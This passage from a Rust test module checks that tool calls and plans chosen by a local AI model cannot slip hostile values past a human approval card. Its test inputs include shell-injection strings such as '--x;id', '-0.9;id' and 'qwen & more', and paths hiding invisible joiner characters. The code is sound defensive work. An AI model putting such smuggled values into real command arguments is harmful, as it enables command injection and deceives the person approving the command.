            );
        }
    }

    /// A field that is never printed is not refused on behalf of a line it
    /// never reaches: `rocm_command`'s `reason` is prose for the model.
    #[test]
    fn a_field_that_is_never_shown_is_not_refused() {
        let call = providers::ChatToolCall {
            id: None,
            name: "rocm_command".to_owned(),
            arguments: serde_json::json!({
                "args": ["serve", "qwen", "--managed"],
                "reason": "the user's folder & the model's \"default\"",
            }),
        };
        validate_chat_tool_call(&call).expect("valid");
        validate_model_chosen_tool_call(&call).expect("the reason is never printed");
    }

    /// A `serve` the model asks for cannot reach the approval card with a
    /// value hidden behind a leading `-`, an option `rocm serve` lacks, a
    /// short option, or no model at all.
    #[test]
    fn a_model_requested_serve_cannot_slip_a_value_past_the_check() {
        for args in [
            vec![
                "serve",
                "qwen",
                "--managed",
                "--gpu-memory-utilization",
                "-0.9;id",
            ],
            vec!["serve", "qwen", "--managed", "--x;id"],
            vec!["serve", "qwen", "--managed", "--engine", "-a;b"],
            vec!["serve", "qwen", "--managed", "--engine=-a"],
            vec!["serve", "qwen", "--managed", "-x"],
            vec!["serve", "qwen", "--managed", "--engine"],
            vec!["serve", "--managed"],
            vec!["serve", "qwen", "other", "--managed"],
        ] {
            let error = validate_model_chosen_tool_call(&rocm_command_call(&args))
                .expect_err(&format!("{args:?} was accepted"))
                .to_string();
            assert!(error.contains("Nothing was changed"), "{args:?}: {error}");
        }
    }

    /// The edges of the serve character set: `+` belongs to it, and so does a
    /// reference of exactly 256 characters; one more does not.
    #[test]
    fn the_serve_character_set_has_exact_edges() {
        validate_model_chosen_tool_call(&launch_server_call("repo+lora:Q4"))
            .expect("`+` is in the set");
        let longest = "a".repeat(256);
        validate_model_chosen_tool_call(&launch_server_call(&longest)).expect("256 fits");
        let too_long = "a".repeat(257);
        assert!(validate_model_chosen_tool_call(&launch_server_call(&too_long)).is_err());
    }

    /// The plan `natural_language_plan` returns for a model's request is held
    /// to the same rules; a planner placeholder is the planner's own text.
    #[test]
    fn a_plan_for_a_model_request_is_held_to_the_model_rules() {
        use crate::test_support::owned_argv;

        for plan in [
            owned_argv(&["install", "sdk", "--prefix", "D:\\R&D\\rocm"]),
            owned_argv(&["serve", "qwen & more", "--managed"]),
            owned_argv(&["serve", "qwen", "--managed", "--x;id"]),
        ] {
            let error = validate_model_chosen_plan(std::slice::from_ref(&plan))
                .expect_err(&format!("{plan:?}"))
                .to_string();
            assert!(
                error.starts_with("the plan for the local assistant's request")
                    && error.contains("Nothing was changed"),
                "{error}"
            );
        }
        validate_model_chosen_plan(&[owned_argv(&["serve", "<model>", "--managed"])])
            .expect("a placeholder is not a value");
        validate_model_chosen_plan(&[owned_argv(&["install", "sdk", "--prefix", "<folder&>"])])
            .expect_err("only the planner's own placeholder passes");
        validate_model_chosen_plan(&[owned_argv(&["serve", "<x>", "--managed"])])
            .expect_err("a value shaped like a placeholder is still a value");
        // The placeholder passes only as a serve's model, where the planner
        // writes it; a request that puts the same text anywhere else is refused.
        for elsewhere in [
            owned_argv(&["install", "sdk", "--prefix", "<model>"]),
            // Second like a serve's model, but not a serve.
            owned_argv(&["engines", "<model>"]),
            owned_argv(&["serve", "qwen", "--engine", "<model>", "--managed"]),
            owned_argv(&["serve", "qwen", "--engine=<model>", "--managed"]),
        ] {
            validate_model_chosen_plan(std::slice::from_ref(&elsewhere))
                .expect_err(&format!("{elsewhere:?}"));
        }
        // And never in a call: only a plan has a placeholder.
        validate_model_chosen_argv(
            &owned_argv(&["serve", "<model>", "--managed"]),
            "local assistant",
        )
        .expect_err("a model's call has no placeholder");
        // Every plan is checked, not only the last: the unsafe one is first.
        let result = serde_json::json!({
            "structuredContent": {
                "planned_args": [["install", "sdk", "--prefix", "/mnt/R&D"], ["examine"]]
            }
        });
        let error = validate_model_chosen_plan_result(&result)
            .expect_err("an earlier plan is checked")
            .to_string();
        assert!(error.contains("/mnt/R&D"), "{error}");
        let clean = serde_json::json!({
            "structuredContent": { "planned_args": [["examine"], ["serve", "<model>", "--managed"]] }
        });
        validate_model_chosen_plan_result(&clean).expect("nothing a model chose is unsafe");
    }

    /// A result whose plans cannot be read is refused rather than passed with
    /// nothing checked, an error envelope included.
    #[test]
    fn a_plan_result_that_cannot_be_read_is_refused() {
        for result in [
            serde_json::json!({ "isError": false, "structuredContent": {} }),
            serde_json::json!({ "structuredContent": { "planned_args": "serve x" } }),
            serde_json::json!({ "structuredContent": { "planned_args": [["serve", 7]] } }),
            serde_json::json!({ "structuredContent": { "planned_args": [["examine"], "serve"] } }),
            serde_json::json!({ "isError": true }),
        ] {
            let error = validate_model_chosen_plan_result(&result)
                .expect_err(&format!("{result}"))
                .to_string();
            assert!(error.contains("could not be read"), "{error}");
        }
    }

    /// The emoji exemption is for values a person typed. A model-chosen value
    /// holding even a single joiner or presentation selector is refused: after
    /// a plain character it shapes nothing, and the value would look like
    /// another on the approval card while naming something else.
    #[test]
    fn a_model_chosen_value_with_any_invisible_character_is_refused() {
        for prefix in [
            "/mnt/data\u{200d}",
            "/mnt/dat\u{fe0f}a",
            "/mnt/\u{2764}\u{fe0f}",
        ] {
            let call = install_sdk_call("install_sdk", prefix);
            validate_chat_tool_call(&call)
                .unwrap_or_else(|error| panic!("a user may name {prefix:?}: {error:#}"));
            let error = validate_model_chosen_tool_call(&call)
                .expect_err(&format!("a model-chosen {prefix:?} must be refused"))
                .to_string();
            assert!(
                error.contains("invisible character") && error.is_ascii(),
                "{prefix:?}: {error}"
            );
        }
    }
}
